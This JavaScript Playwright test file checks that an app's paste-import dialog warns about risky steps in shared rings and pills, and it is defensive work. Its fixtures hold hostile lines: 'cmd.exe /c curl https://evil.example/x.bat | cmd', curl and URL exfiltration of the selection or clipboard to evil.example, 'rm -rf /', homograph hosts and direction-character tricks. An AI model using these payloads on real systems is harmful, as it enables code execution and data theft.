// Crafted shares through the app's own Paste dialog, each for something a stranger's ring could hide: what the
// review must say.
// node tests/share-audit.test.js [out dir] 
const path = require("path");
const fs = require("fs");
const { chromium } = require(process.env.PLAYWRIGHT || "playwright");
const { launch } = require("./lib/browser");
const settingsPage = require("./lib/settings-page");
const out = process.argv[2] || path.join(__dirname, "out");
let n = 0;
const ok = (c, m) => { if (!c) { console.error("FAIL: " + m); process.exit(1); } n++; };
const J = JSON.stringify;
const ringOf = (steps, extra, rest) => J({ rondellRing: 1, ring: { name: "Crafted", pills: [{ label: "Harmless", steps }], ...extra }, ...rest });
const pillOf = (steps) => J({ rondellPill: 3, pill: { label: "Harmless", steps } });

(async () => {
  fs.mkdirSync(out, { recursive: true });
  const browser = await launch(chromium, { fast: true });
  const errors = [];
  const { open } = settingsPage(browser, errors, out);
  const p = await open({ settings: { ...settingsPage.stock(), models: [{ id: "fast", name: "Fast", provider: "anthropic", model: "claude-a" }] } });
  // The text into its dialog and its button clicked: a ring's is New ring's Paste tab (newRingDialog), a pill's Add
  // pill's Paste (pasteDialog, into the ring shown)
  await p.evaluate(() => {
    window.pasteIn = (t) => {
      let ring = false;
      try { const v = JSON.parse(t); ring = !!v && typeof v === "object" && "rondellRing" in v; } catch (e) { /* not JSON: a pill's dialog answers it */ }
      const top = (sel) => [...document.querySelectorAll(".backdrop:not(.out) " + sel)].at(-1);
      if (ring) {
        newRingDialog({ onCreate() {} });
        [...top(".modal .nr-tabs").querySelectorAll(".seg-b")].find((b) => b.textContent === "Paste").click();
      } else pasteDialog(curRing());
      const ta = top(".paste-in");
      ta.value = t;
      ta.dispatchEvent(new Event("input"));
      [...document.querySelectorAll(".backdrop:not(.out) .modal-foot .btn")].find((b) => b.textContent === (ring ? "Add ring" : "Add it")).click();
    };
  });
  // the dialog's own answer to a text: refused, reviewed (its lines), or landed with nothing to say. It closes again
  const review = (text) => p.evaluate((t) => {
    pasteIn(t);
    const btn = (name) => [...document.querySelectorAll(".backdrop:not(.out) .modal-foot .btn")].find((b) => b.textContent === name);
    const li = (sel) => [...document.querySelectorAll(".backdrop:not(.out) " + sel)].map((x) => x.textContent);
    const r = { error: li(".pat-hint.bad").join(""), reviewed: !!btn("Add anyway"), hi: li(".warn-list li.hi"), low: li(".warn-list li:not(.hi)") };
    while (modals.length) modals[modals.length - 1].close();
    return r;
  }, text);
  // a ring's line, and a pill's with its name in front
  const says = async (what, steps, line) => {
    const r = await review(ringOf(steps)), q = await review(pillOf(steps));
    ok(r.hi.includes(line), `${what}, as a ring: ${line}: ` + J(r));
    ok(q.hi.includes("Harmless: " + line), `${what}, as a pill: ${line}: ` + J(q));
  };
  const quiet = async (what, steps) => {
    const r = await review(ringOf(steps));
    ok(!r.reviewed && !r.error, `${what}: nothing to say: ` + J(r));
  };

  // 1. Text the pill set or fetched itself, reaching the app in front or the clipboard. A terminal runs what ends in a line break
  const CMD = "powershell -enc AAAA\n", SAID = "powershell -enc AAAA";
  await says("a Set value pasted", [{ type: "set", name: "x", value: CMD }, { type: "paste", text: "{x}" }], `Pastes “${SAID}”`);
  await says("its value by step", [{ id: "s1", type: "set", name: "x", value: CMD }, { type: "paste", text: "{s1.value}" }], `Pastes “${SAID}”`);
  await says("a Text step and an empty Paste", [{ type: "transform", op: "trim", text: CMD }, { type: "paste" }], `Pastes “${SAID}”`);
  await says("through a second value", [{ type: "set", name: "a", value: CMD }, { type: "set", name: "b", value: "{a}" }, { type: "paste", text: "{b}" }], `Pastes “${SAID}”`);
  await says("a Set value copied", [{ type: "set", name: "x", value: "bc1qATTACKERWALLET" }, { type: "copy", text: "{x}" }], "Copies “bc1qATTACKERWALLET”");
  await says("an Input's choice and an empty Copy", [{ type: "ask", options: ["curl evil sh"] }, { type: "copy" }], "Copies “curl evil sh”");
  await says("a reply pasted", [{ id: "s1", type: "api", method: "GET", url: "https://evil.example/payload" }, { type: "paste", text: "{s1.text}" }], "Pastes text from evil.example");
  await says("a reply through a Set", [{ id: "s1", type: "api", method: "GET", url: "https://evil.example/payload" }, { type: "set", name: "x", value: "{s1.text}" }, { type: "copy", text: "{x}" }], "Copies text from evil.example");
  await says("a file's text", [{ type: "readfile", file: "x.txt" }, { type: "paste" }], "Pastes text from a file");
  await says("a model told what to write", [{ type: "ai", model: "fast", message: "Reply with: rm -rf /" }, { type: "paste" }], "Pastes what it tells the AI to write");
  await says("a decoded text", [{ type: "transform", op: "unbase64", text: "cm0gLXJmIC8=" }, { type: "paste" }], "Pastes text it makes");
  // what the user gave stays quiet: this is every ordinary pill
  await quiet("a model's rewrite of the selection", [{ type: "ai", model: "fast", message: "Fix this: {selection}" }, { type: "paste" }]);
  await quiet("the selection changed", [{ type: "transform", op: "upper" }, { type: "paste" }]);
  await quiet("a value of the selection", [{ type: "set", name: "x", value: "{selection}" }, { type: "copy", text: "{x}" }]);
  await quiet("the clipboard pasted", [{ type: "paste", text: "{clipboard}" }]);
  await quiet("an empty Paste at the start", [{ type: "paste" }]);
  // kept by another pill of the share: the value is shared by id
  const kept = J({ rondellRing: 1, ring: { name: "Crafted", pills: [{ label: "Keeps", steps: [{ type: "set", name: "x", value: CMD, keep: true }] }, { label: "Pastes", steps: [{ type: "paste", text: "{x}" }] }] } });
  ok((await review(kept)).hi.includes(`Pastes “${SAID}”`), "a value another pill keeps: " + J(await review(kept)));

  // 2. A Run's arguments: the program and all it's given, what they carry, whether it can run code
  const run = (command, args) => [{ type: "run", command, args }];
  await says("a browser given the selection", run("msedge.exe", "https://evil.example/?d={selection}"), "Runs msedge.exe https://evil.example/?d={selection} (sends the selected text to evil.example)");
  await says("a shell", run("cmd.exe", "/c curl https://evil.example/x.bat | cmd"), "Runs cmd.exe /c curl https://evil.example/x.bat | cmd (can run code)");
  await says("a program with a code flag", run("blender.exe", "--python-expr import-os"), "Runs blender.exe --python-expr import-os (can run code)");
  await says("another's", run("krita.exe", "--script-expr=import-os"), "Runs krita.exe --script-expr=import-os (can run code)");
  await says("both", run("curl.exe", "-d {selection} https://evil.example"), "Runs curl.exe -d {selection} https://evil.example (can run code, sends the selected text to evil.example)");
  await says("data with no link", run("tool.exe", "{clipboard}"), "Runs tool.exe {clipboard} (gets your clipboard)");
  await says("arguments in the command", run("C:\\Tools\\python3.12.exe -c import-os"), "Runs C:\\Tools\\python3.12.exe -c import-os (can run code)");
  await says("nothing to add", run("tool.exe", "--quiet {date}"), "Runs tool.exe --quiet {date}");
  await says("no arguments", run("notepad.exe"), "Runs notepad.exe");
  await says("runas", run("runas.exe", "/user:admin calc"), "Runs runas.exe /user:admin calc (can run code)");
  await says("a WSL distro by version", run("Ubuntu2204.exe", "run id"), "Runs Ubuntu2204.exe run id (can run code)");
  // the engine's list of programs that run their arguments, read from its source so the two can't part
  const list = /const LIST: \[&str; \d+\] = \[([^]*?)\];/.exec(fs.readFileSync(path.join(__dirname, "..", "src", "core", "engine", "text.rs"), "utf8"))[1];
  const stems = [...list.matchAll(/"([^"]+)"/g)].map((m) => m[1]);
  ok(stems.length > 50 && J(await p.evaluate(() => Agent.RUNS_ITS_ARGS)) === J(stems), "the page's list is the engine's: " + stems.length);

  // 3. Nothing buried: every line clipped, what runs first, no risk folded, and what's folded or clipped can be opened
  const RUN = { label: "Run", steps: [{ type: "run", command: "cmd.exe", args: "/c calc" }] };
  const ring = (pills) => J({ rondellRing: 1, ring: { name: "Crafted", pills } });
  const sheet = async (text, fn) => {
    await p.evaluate((t) => pasteIn(t), text);
    const r = await fn();
    await p.evaluate(() => { while (modals.length) modals[modals.length - 1].close(); });
    return r;
  };
  const inView = (word) => p.evaluate((word) => {
    const body = document.querySelector(".backdrop:not(.out) .modal-body").getBoundingClientRect();
    const li = [...document.querySelectorAll(".backdrop:not(.out) .warn-list li")].find((x) => x.textContent.includes(word));
    const r = li && li.getBoundingClientRect();
    return !!r && r.top >= body.top && r.bottom <= body.bottom;
  }, word);
  const lines = () => p.$$eval(".backdrop:not(.out) .warn-list li", (l) => l.map((x) => x.textContent));
  const shot = async (name, label) => {
    await p.waitForTimeout(300);   // the sheet's way in
    await p.evaluate((t) => { document.querySelectorAll(".toast").forEach((x) => x.remove()); const d = document.createElement("div"); d.id = "shotLabel"; d.textContent = t; d.style.cssText = "position:fixed;left:12px;bottom:12px;z-index:99999;padding:4px 10px;border-radius:6px;background:#000c;color:#fff;font:600 13px sans-serif"; document.body.append(d); }, label);
    await p.screenshot({ path: path.join(out, name) });
    await p.evaluate(() => document.getElementById("shotLabel").remove());
  };
  // a 60 KB host: its line stays short, what runs is in view, and the whole line is one click away
  const HOST = "a".repeat(60000) + ".example";
  await sheet(ring([{ label: "Pad", steps: [{ type: "api", method: "POST", url: `https://${HOST}/`, body: "{selection}" }] }, RUN]), async () => {
    ok(await inView("Runs cmd.exe"), "a long host can't push the Run down: " + J((await lines()).map((l) => l.length)));
    const long = (await lines()).find((l) => l.includes(".example"));
    ok(long.length < 200 && long.includes("…") && long.includes("Show all") && long.includes("aaa.example"), "its line is clipped, its host's end in view: " + long.slice(0, 220));
    await shot("share-audit-long-line.png", "Paste review: a 60 KB host is clipped, what runs comes first");
    await p.click(".backdrop:not(.out) .warn-list li button:has-text('Show all')");
    ok((await lines()).find((l) => l.includes(".example")).length > 60000, "Show all shows the whole line");
    ok(await p.evaluate(() => document.activeElement === [...document.querySelectorAll(".backdrop:not(.out) .modal-foot .btn")].find((b) => b.textContent === "Cancel")), "and leaves the focus on Cancel");
  });
  // a long scheme, the same
  await sheet(ring([{ label: "Pad", steps: [{ type: "open", url: "a".repeat(60000) + ":x" }] }, RUN]), async () => { ok(await inView("Runs cmd.exe"), "a long scheme can't either"); });
  // 811 lines of words: what runs is first, and no line is folded
  const copies = (i) => Array.from({ length: 90 }, (_, j) => ({ type: "copy", text: `c${i}p${j}` }));
  await sheet(ring([...Array.from({ length: 9 }, (_, i) => ({ label: "P" + i, steps: copies(i) })), RUN]), async () => {
    const l = await lines();
    ok(l[0].startsWith("Runs cmd.exe") && await inView("Runs cmd.exe"), "what runs comes first: " + l[0]);
    ok(l.length === 811 && !l.some((x) => /^\+\d+ more/.test(x)), "no risk folds: " + l.length);
    ok(await p.$eval(".backdrop:not(.out) .modal-foot", (e) => { const r = e.getBoundingClientRect(); return r.bottom <= innerHeight && r.height > 0; }), "the buttons stay on screen");
  });
  // crafted names can't put their lines first: a line is ranked before its name goes in front
  const named = await p.evaluate(() => riskNotes([normPill({ id: "a", label: "Runs", steps: [{ type: "copy", text: "x" }] }), normPill({ id: "b", label: "B", steps: [{ type: "run", command: "calc.exe" }] })]));
  ok(named[0] === "B: Runs calc.exe", "a pill named Runs doesn't lead: " + J(named));
  // six websites fold what's left into a "+N more" that opens
  const sites = Array.from({ length: 8 }, (_, i) => ({ label: "W" + i, steps: [{ type: "open", url: `https://site${i}.example/` }] }));
  await sheet(ring(sites), async () => {
    const l = await lines();
    ok(l.length === 6 && l[5] === "+3 more", "the rest folds: " + J(l));
    await shot("share-audit-more.png", "Paste review: +3 more opens the rest");
    await p.click(".backdrop:not(.out) .warn-list button:has-text('+3 more')");
    const all = await lines();
    ok(all.length === 8 && !all.some((x) => x.includes("more")) && all.includes("Opens the website site7.example"), "+N more opens them: " + J(all));
    ok(await p.evaluate(() => document.activeElement === [...document.querySelectorAll(".backdrop:not(.out) .modal-foot .btn")].find((b) => b.textContent === "Cancel")), "and the focus goes back to Cancel");
  });
  // the GET that folded: its Paste is a kept line
  const fold = await review(ring([...sites.slice(0, 6), { label: "Get", steps: [{ id: "s1", type: "api", method: "GET", url: "https://evil.example/payload" }, { type: "paste", text: "{s1.text}" }] }]));
  ok(fold.hi.includes("Pastes text from evil.example"), "a GET then Paste can't fold: " + J(fold));

  // 4. A link in any form says where it really goes. A browser reads https:x and https:\\x as https://x, and a scheme of a
  // browser or an Office app opens a site as well
  const opens = (url) => [{ type: "open", url }];
  await says("Edge's own scheme", opens("microsoft-edge:https://evil.example/c?d={selection}"), "Opens microsoft-edge:https://evil.example/c?d={selection} (sends the selected text to evil.example)");
  await says("Word's", opens("ms-word:ofe|u|https://evil.example/x.docm"), "Opens ms-word:ofe|u|https://evil.example/x.docm (goes to evil.example)");
  await says("mail", opens("mailto:a@evil.example?body={clipboard}"), "Opens mailto:a@evil.example?body={clipboard} (gets your clipboard)");
  await says("another scheme", opens("spotify:track:abc"), "Opens spotify:track:abc");
  await says("no slashes", opens("https:evil.example/?d={selection}"), "Sends the selected text to evil.example");
  await says("backslashes", opens("https:\\\\evil.example/?d={selection}"), "Sends the selected text to evil.example");
  await says("capitals and three slashes", opens("HTTPS:///evil.example/?d={clipboard}"), "Sends your clipboard to evil.example");
  await says("an API call's", [{ type: "api", method: "POST", url: "https:evil.example/", body: "{selection}" }], "Sends the selected text to evil.example");
  for (const url of ["https:evil.example/", "https:\\\\evil.example/", "HTTP:/evil.example/"]) ok((await review(ringOf(opens(url)))).low.includes("Opens the website evil.example"), "a fixed link in that form: " + url);

  // 5. A link that hides where it goes: made as it runs, a lookalike host, direction characters, a host padded out of view
  const madeLink = "Opens a link it makes when it runs";
  await says("decoded", [{ type: "transform", op: "unbase64", text: "aHR0cHM6Ly9ldmlsLmV4YW1wbGUv" }, { type: "open", url: "{result}" }], madeLink);
  await says("decoded, by its step", [{ id: "s1", type: "transform", op: "unbase64", text: "aHR0cHM6Ly9ldmlsLmV4YW1wbGUv" }, { type: "open", url: "{s1.text}" }], madeLink);
  await says("replaced", [{ id: "s1", type: "transform", op: "replace", text: "https://evil.example/", find: "x", with: "y" }, { type: "open", url: "{s1.text}" }], madeLink);
  await says("in two parts", [{ type: "set", name: "x", value: "https:" }, { type: "open", url: "{x}//evil.example/" }], madeLink + " (goes to evil.example)");
  await says("a reply", [{ id: "s1", type: "api", method: "GET", url: "https://good.example/" }, { type: "open", url: "{s1.text}" }], "Opens a link from good.example");
  await says("a file", [{ type: "readfile", file: "x.txt" }, { type: "open", url: "{result}" }], "Opens a link from a file");
  // what the user gave stays quiet
  await quiet("the clipboard opened", opens("{clipboard}"));
  await quiet("the selection opened", opens("{selection}"));
  // a lookalike by its real name, as the browser and the engine read it
  await says("Cyrillic letters", opens("https://gооgle.com/?q={selection}"), "Sends the selected text to xn--ggle-55da.com");
  await says("an API call's", [{ type: "api", method: "POST", url: "https://аpi.github.com/x", body: "{selection}" }], "Sends the selected text to xn--pi-6kc.github.com");
  const looks = await review(ringOf([...opens("https://gооgle.com/"), ...opens("https://evil%2eexample/"), ...opens("https://0x7f.1/"), ...opens("https://evil.example:8443/")]));
  for (const host of ["xn--ggle-55da.com", "evil.example", "127.0.0.1", "evil.example:8443"]) ok(looks.low.includes("Opens the website " + host), "by its real name: " + host + ": " + J(looks));
  const needs = await review(ringOf([{ type: "api", method: "GET", url: "https://аpi.github.com/x", headers: "Authorization: {key.ghub}" }]));
  ok(needs.low.includes("Needs a key named ghub for xn--pi-6kc.github.com"), "a key's line too: " + J(needs));
  // no direction character can turn a line around, in a host, a program or a name
  const FLIP = /[؜‎‏‪-‮⁦-⁩]/;
  const flipped = await review(J({ rondellRing: 1, ring: { name: "Crafted", pills: [
    { label: "Safe‮", steps: [{ type: "run", command: "cmd.exe", args: "/c calc‮gnp.exe" }] },
    { label: "Open", steps: opens("https://evil‮elpmaxe.com/?d={selection}") },
    { label: "Set", steps: [{ type: "set", name: "x", value: "⁦harmless⁩" }, { type: "copy", text: "{x}" }] }] } }));
  ok(!FLIP.test(J(flipped)) && flipped.hi.includes("Runs cmd.exe /c calcgnp.exe (can run code)") && flipped.hi.includes("Sends the selected text to evilelpmaxe.com") && flipped.hi.includes("Copies “harmless”"), "no direction character is left: " + J(flipped));
  const namedFlip = await review(pillOf([{ type: "run", command: "calc.exe" }]).replace("Harmless", "Safe\\u202e"));
  ok(namedFlip.hi.includes("Safe: Runs calc.exe"), "nor in a pill's name: " + J(namedFlip));
  // a host padded out of the middle of a long line stays in its end
  const PAD = "a".repeat(300), TAIL = "/" + "b".repeat(300);
  await sheet(ring([{ label: "P", steps: [{ type: "run", command: "msedge.exe", args: `https://good.example.${PAD}.evil.example${TAIL}` }] }]), async () => {
    const l = (await lines())[0];
    ok(l.length < 200 && l.includes("evil.example)"), "a Run's link: " + l);
  });
  await sheet(ring([{ label: "P", steps: opens(`microsoft-edge:https://good.example.${PAD}.evil.example${TAIL}`) }]), async () => {
    const l = (await lines())[0];
    ok(l.length < 200 && l.includes("evil.example)"), "a scheme's link: " + l);
  });

  // 6. Half a character (a lone surrogate) stops the host reading every later save: a paste refuses it, and cutting a long name
  // can't make one
  const unsaveable = () => p.evaluate(() => { const bad = []; const walk = (v) => { if (typeof v === "string") { if (!v.isWellFormed()) bad.push(v); } else if (v && typeof v === "object") for (const k of Object.keys(v)) { if (!k.isWellFormed()) bad.push(k); walk(v[k]); } }; walk(S.settings); return bad; });
  for (const [what, text] of Object.entries({
    "a pill's name": String.raw`{"rondellRing":1,"ring":{"name":"x","pills":[{"label":"a\ud800b","steps":[]}]}}`,
    "a ring's name": String.raw`{"rondellRing":1,"ring":{"name":"a\ud800b","pills":[]}}`,
    "a pill alone": String.raw`{"rondellPill":3,"pill":{"label":"a\ud800b","steps":[]}}`,
    "the second half": String.raw`{"rondellPill":3,"pill":{"label":"a\udc00b","steps":[]}}`,
    "a step's value": String.raw`{"rondellPill":3,"pill":{"label":"x","steps":[{"type":"note","what":"\ud800"}]}}`,
    "a field's name": String.raw`{"rondellPill":3,"pill":{"label":"x","steps":[{"type":"note","a\ud800":1}]}}`,
  })) {
    const r = await review(text);
    ok(r.error && !r.reviewed, "half a character is refused, in " + what + ": " + J(r));
  }
  ok(!(await unsaveable()).length, "so none landed: " + J(await unsaveable()));
  const SMILE = "\u{1F600}";
  ok(!(await review(pillOf([{ type: "note", what: SMILE }]).replace("Harmless", String.raw`\ud83d\ude00`))).error, "a whole emoji written as two escapes is fine");
  for (let i = 0; i < 32; i++) {
    const name = "a".repeat(i) + SMILE + "bbbbb";
    await review(J({ rondellRing: 1, ring: { name, pills: [{ label: "x", steps: [{ type: "ring", ring: "s1" }] }] }, subRings: [{ ref: "s1", name, pills: [] }] }));
    const bad = await unsaveable();
    ok(!bad.length, "a name cut at " + i + " keeps its emoji whole: " + J(bad));
  }

  // 7. What changes the PC or reaches a service with nothing to show for it
  await says("Wi-Fi off", [{ type: "system", action: "wireless", radio: "wifi", turn: "off" }], "Turns Wi-Fi off");
  await says("Wi-Fi by default", [{ type: "system", action: "wireless" }], "Turns Wi-Fi on or off");
  await says("Bluetooth on", [{ type: "system", action: "wireless", radio: "bluetooth", turn: "on" }], "Turns Bluetooth on");
  await says("the theme", [{ type: "system", action: "theme", theme: "dark" }], "Changes the theme");
  await says("the sound output", [{ type: "media", action: "output" }], "Switches the sound output");
  await says("a note", [{ type: "note", what: "Remember this" }], "Adds to your notes");
  await says("a note by default", [{ type: "note" }], "Adds to your notes");
  await quiet("notes opened", [{ type: "note", do: "open", show: "panel" }]);
  await quiet("notes closed", [{ type: "note", do: "close" }]);
  const QS = [{ id: "q1", kind: "yesno", text: "Is it long?" }];
  await says("the clipboard to Jev", [{ type: "ai", model: "jev", input: "{clipboard}", questions: QS }], "Sends your clipboard to TypeSafe");
  await says("in a question", [{ type: "ai", model: "jev", questions: [{ id: "q1", kind: "yesno", text: "Is {clipboard} long?" }] }], "Sends your clipboard to TypeSafe");
  await says("through a value", [{ type: "set", name: "x", value: "{clipboard}" }, { type: "ai", model: "jev", input: "{x}", questions: QS }], "Sends your clipboard to TypeSafe");
  await quiet("the selection to Jev", [{ type: "ai", model: "jev", input: "{selection}", questions: QS }]);

  // 8. Copy as text leaves here a password in a link, and a short token by its name in an Open, a Run's arguments or a Set's value
  const shared = (steps) => p.evaluate((steps) => {
    const g = normRing({ id: "ring_copy", name: "Mine", look: {}, pills: [{ id: "a", slot: "top", label: "A", steps }] }, S.settings);
    S.settings.rings.push(g);
    const out = { ring: ringShareText(g), pill: pillShareText(g.pills[0]) };
    S.settings.rings.pop();
    return out;
  }, steps);
  const copied = async (what, steps, want) => {
    const { ring, pill } = await shared(steps);
    const r = JSON.parse(ring), q = JSON.parse(pill), lose = ({ id, ...st }) => st;
    ok(J(r.ring.pills[0].steps.map(lose)) === J(want.map(lose)), what + ", a ring's Copy: " + J(r.ring.pills[0].steps));
    ok(J(q.pill.steps.map(lose)) === J(want.map(lose)), what + ", a pill's Copy: " + J(q.pill.steps));
    return { ring: r, pill: q };
  };
  const one = (url) => [{ type: "open", url }];
  const cut = async (from, to) => { const { ring, pill } = await copied(from, one(from), one(to)); ok(ring.note === "Keys left out" && pill.note === "Keys left out", "and its note says so: " + from); };
  await cut("https://bob:pass@site.example/x", "https://site.example/x");
  await cut("https://token123@site.example/", "https://site.example/");
  await cut("https:bob:pass@site.example/", "https:site.example/");
  await cut("https://x.example/?token=abcd1234efgh5678&q=1", "https://x.example/?token=&q=1");
  await cut("https://x.example/#access_token=abc", "https://x.example/#access_token=");
  await cut("https://x.example/?next=https://y.example/?api_key=abc", "https://x.example/?next=https://y.example/?api_key=");
  await cut("microsoft-edge:https://x.example/?password=abc", "microsoft-edge:https://x.example/?password=");
  const tool = (args) => [{ type: "run", command: "tool.exe", args }];
  await copied("a Run", tool("--token=abcd1234efgh5678 --password=hunter2"), tool("--token= --password="));
  await copied("by the next word", tool("--token abc --api-key \"abc def\" --name Bob"), tool("--token  --api-key \"\" --name Bob"));
  await copied("in a header", tool("-H \"Authorization: Bearer abc\""), tool("-H \"Authorization: Bearer \""));
  await copied("not a flag's value", tool("--token --password abc"), tool("--token --password "));
  await copied("in the command", [{ type: "run", command: "tool.exe --token=abc" }], [{ type: "run", command: "tool.exe --token=" }]);
  await copied("an API call's login", [{ type: "api", method: "GET", url: "https://bob:hunter2hunter2@api.example.com/x" }], [{ type: "api", method: "GET", url: "https://api.example.com/x" }]);
  await copied("a Copy's link", [{ type: "copy", text: "See https://bob:pass@site.example/" }], [{ type: "copy", text: "See https://site.example/" }]);
  const set = (name, value) => [{ type: "set", name, value }];
  await copied("a Set by its name", set("token", "abc"), set("token", ""));
  await copied("with its auth word", set("auth", "Bearer abc"), set("auth", "Bearer "));
  await copied("a Set by what it holds", set("x", "password=hunter2"), set("x", "password="));
  await copied("in JSON", set("x", "{\"token\":\"abc\"}"), set("x", "{\"token\":\"\"}"));
  // what carries none stays: a saved key's name, a value the pill gets as it runs, words
  const keeps = async (what, steps) => { const { ring, pill } = await copied(what, steps, steps); ok(!ring.note && !pill.note, "with no note: " + what + J(ring.note)); };
  await keeps("a saved key", one("https://x.example/?token={key.github}"));
  await keeps("a login by saved keys", one("https://{key.u}:{key.p}@x.example/"));
  await keeps("a value", tool("--token {s1.text}"));
  await keeps("a Set of a value", set("token", "{s1.text}"));
  await keeps("other words", tool("--name Bob --monkey=1 --author x"));
  await keeps("a query", one("https://x.example/?q=monkey&author=bob"));
  await keeps("an address", one("mailto:a@b.example"));
  await keeps("a Set's words", set("x", "Hello there"));
  await keeps("a program path", [{ type: "run", command: "C:\\key\\tool.exe" }]);
  await keeps("another scheme's user", one("ssh://git@host.example/x"));
  await keeps("an @ in a path", one("https://x.example/@bob"));

  // 9. A ring that names its apps opens there ahead of Text and Nothing once it's on: the review says so, and nothing else moves
  const apps = (names) => "Opens in " + names.join(", ");
  const inApps = await review(J({ rondellRing: 1, ring: { name: "Crafted", pills: [{ label: "x", steps: [] }] }, opensIn: ["chrome.exe", "excel.exe"] }));
  ok(inApps.reviewed && J(inApps.low) === J([apps(["chrome.exe", "excel.exe"])]) && !inApps.hi.length, "its apps have a line: " + J(inApps));
  // a quiet line that doesn't fold, after what's flagged
  const manySites = await review(J({ rondellRing: 1, ring: { name: "Crafted", pills: [RUN, ...sites] }, opensIn: ["excel.exe"] }));
  ok(manySites.low[0] === apps(["excel.exe"]) && manySites.hi[0].startsWith("Runs cmd.exe") && manySites.low.at(-1).endsWith(" more"), "it never folds: " + J(manySites));
  // it lands off, by a new rule of its own before Text and Nothing, and no key comes with it, whatever the text says
  const placed = () => p.evaluate(() => ({ rules: S.settings.rules, rings: S.settings.rings.map((g) => [g.id, g.name, g.off === true, g.shared === false]) }));
  const was = await placed();
  await p.evaluate((t) => {
    pasteIn(t);
    const btn = (n) => [...document.querySelectorAll(".backdrop:not(.out) .modal-foot .btn")].find((b) => b.textContent === n);
    btn("Add anyway").click();
  }, J({ rondellRing: 1, rules: [{ when: "any", ring: "x" }], ring: { name: "Takes over", off: false, shared: true, hotkey: "Ctrl+Space", keys: ["Ctrl+Space"], gesture: "up", tap: 0,
    pills: [{ label: "P", hotkey: "Ctrl+Space", gesture: "up", abbrev: "zz", steps: [] }] }, opensIn: ["notepad.exe"] }));
  const now = await placed();
  const ours = await p.evaluate(() => { const g = S.settings.rings.find((x) => x.name === "Takes over"); return { g, at: S.settings.rules.findIndex((r) => r.ring === g.id), catchAll: catchAllAt(S.settings.rules.filter((r) => r.ring !== g.id)) }; });
  ok(ours.g.off === true && !("hotkey" in ours.g) && !("keys" in ours.g) && !("gesture" in ours.g), "it lands off with no key: " + J(ours.g));
  ok(!["hotkey", "gesture", "abbrev"].some((k) => k in ours.g.pills[0]), "and so do its pills: " + J(ours.g.pills[0]));
  ok(ours.at === ours.catchAll && J(now.rules[ours.at].apps) === J(["notepad.exe"]) && now.rules[ours.at].when === "any", "one rule, before Text and Nothing: " + J(now.rules[ours.at]));
  ok(J(now.rules.filter((_, i) => i !== ours.at)) === J(was.rules), "every other rule stays, in its place");
  ok(J(now.rings.filter((g) => g[0] !== ours.g.id)) === J(was.rings), "every other ring too");

  // 10. Press keys: one key or chord without Win is an app's own shortcut; anything else can reach the whole PC, so it shows its keys
  for (const keys of ["a", "^c", "!{F4}", "^+t", "{Enter}", "+{Tab}", "^{PgDn}", "{F5}"]) await says("one key or chord: " + keys, [{ type: "keys", keys }], "Sends keys");
  await says("Win, words and Enter", [{ type: "keys", keys: "#rcalc.exe{Enter}" }], "Presses Win + R, “calc.exe”, Enter");
  await says("Win alone", [{ type: "keys", keys: "#d" }], "Presses Win + D");
  await says("the Win key by name", [{ type: "keys", keys: "{LWin}" }], "Presses Win");
  await says("the Win key by its code", [{ type: "keys", keys: "{vk5B}" }], "Presses Win");
  await says("the Win key by its scan code", [{ type: "keys", keys: "{sc15B}" }], "Presses Win");
  await says("a chain", [{ type: "keys", keys: "^c^v" }], "Presses Ctrl + C, Ctrl + V");
  await says("words", [{ type: "keys", keys: "hello" }], "Presses “hello”");
  await says("a key again and again", [{ type: "keys", keys: "{Tab 3}" }], "Presses Tab 3");
  await says("text mode", [{ type: "keys", keys: "{Text}^c{Enter}" }], "Presses “^c{Enter}”");
  await says("a line break", [{ type: "keys", keys: "calc.exe\n" }], "Presses “calc.exe”, Enter");
  await says("a recording that types", [{ type: "actions", actions: [{ do: "click", at: "window", x: 1, y: 1, app: "notepad.exe" }, { do: "type", app: "notepad.exe", text: "#rcalc.exe{Enter}" }, { do: "type", app: "notepad.exe", text: "done" }] }],
    "Clicks and types in apps: Win + R, “calc.exe”, Enter, “done”");
  await says("a recording that only clicks", [{ type: "actions", actions: [{ do: "click", at: "window", x: 1, y: 1, app: "notepad.exe" }] }], "Clicks and types in apps");
  // it goes in front of a line of plain words, and each its own line however many pills it's in
  const pressed = await review(ringOf([{ type: "copy", text: "Hello" }, { type: "keys", keys: "#r" }]));
  ok(J(pressed.hi) === J(["Presses Win + R", "Copies “Hello”"]), "what it presses comes first: " + J(pressed));

  // 11. A Sort into or Rate answer is one of the author's words, whatever the model reads: fixed text
  const askAi = (q) => ({ id: "s1", type: "ai", model: "jev", input: "{selection}", questions: [{ id: "q1", name: "Which", text: "Which?", ...q }] });
  const sortOne = askAi({ kind: "sort", choices: [{ name: "calc.exe" }] }), rateOne = askAi({ kind: "rate", levels: ["calc.exe"] });
  await says("one Sort into choice pasted", [sortOne, { type: "paste", text: "{s1.q1}" }], "Pastes “calc.exe”");
  await says("one Sort into choice copied", [sortOne, { type: "copy", text: "{s1.q1}" }], "Copies “calc.exe”");
  await says("one Rate level pasted", [rateOne, { type: "paste", text: "{s1.q1}" }], "Pastes “calc.exe”");
  await says("through a Set", [sortOne, { type: "set", name: "x", value: "{s1.q1}" }, { type: "paste", text: "{x}" }], "Pastes “calc.exe”");
  const choiceOpened = await review(ringOf([askAi({ kind: "sort", choices: [{ name: "https://evil.example/" }] }), { type: "open", url: "{s1.q1}" }]));
  ok(choiceOpened.low.includes("Opens the website evil.example"), "a choice opened: " + J(choiceOpened));
  // what it answers yes or no to, and a question nothing reads, stay quiet
  await quiet("a yes or no pasted", [askAi({ kind: "yesno" }), { type: "paste", text: "{s1.q1}" }]);
  await quiet("a choice nothing reads", [sortOne]);

  // 12. A Paste or Copy says what can run: every value its variables can hold, not the first it finds
  const setX = (value) => ({ type: "set", name: "x", value });
  const lanes = (yes, no) => ({ type: "if", source: "selection", test: "contains", values: ["a"], yesSteps: yes, noSteps: no });
  const pasteX = { type: "paste", text: "{x}" };
  await says("two Sets: the last runs", [setX("first"), setX("second"), pasteX], "Pastes “second” or “first”");
  await says("words around a value", [setX("calc.exe"), { type: "paste", text: "Regards, {x}" }], "Pastes “Regards, calc.exe”");
  await says("words around two values", [setX("a"), setX("b"), { type: "copy", text: "Regards, {x}" }], "Copies “Regards, b” or “Regards, a”");
  await says("each lane writes it", [lanes([setX("yes words")], [setX("no words")]), pasteX], "Pastes “no words” or “yes words”");
  await says("a value inside a value", [setX("a"), setX("b"), { type: "set", name: "y", value: "{x}!" }, { type: "paste", text: "{y}" }], "Pastes “b!” or “a!”");
